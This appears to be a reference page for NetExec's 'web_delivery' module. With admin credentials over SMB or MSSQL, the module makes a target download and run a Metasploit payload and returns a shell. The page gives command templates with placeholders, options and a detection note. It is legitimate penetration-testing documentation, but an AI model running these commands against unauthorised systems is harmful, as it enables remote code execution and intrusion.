# `web_delivery`

> Kicks off a Metasploit Payload using the exploit/multi/script/web_delivery module

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-execution">Execution</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-flash: Execution / shells |
| **Protocols** | `smb`, `mssql` |
| **Requires** | `admin-cred`, `metasploit-handler` |
| **Produces** | <span class="nxc-badge nb-prod-hot">shell</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **a Metasploit handler**.

!!! tip "When to use it"

    One-liner style Metasploit shell delivery through nxc's exec mechanism.

!!! note "Opsec / footprint"

    Downloads and runs a Metasploit web_delivery payload; staged payload traffic is a common detection point.

??? note "Module options (`-o KEY=value`)"

    | Option | Description |
    |---|---|
    | `URL` | URL for the download cradle |
    | `PAYLOAD` | Payload architecture (choices: 64 or 32) Default: 64 |

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M web_delivery -o URL=<value>
    ```

=== "mssql"

    ```bash
    nxc mssql <target> -u <user> -p <pass> -M web_delivery -o URL=<value>
    ```

Options: `URL`, `PAYLOAD` — pass with `-o KEY=value`.

## See also

[`smb` protocol](../protocols/smb.md) · [`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/web_delivery.py` (42 lines)</small>
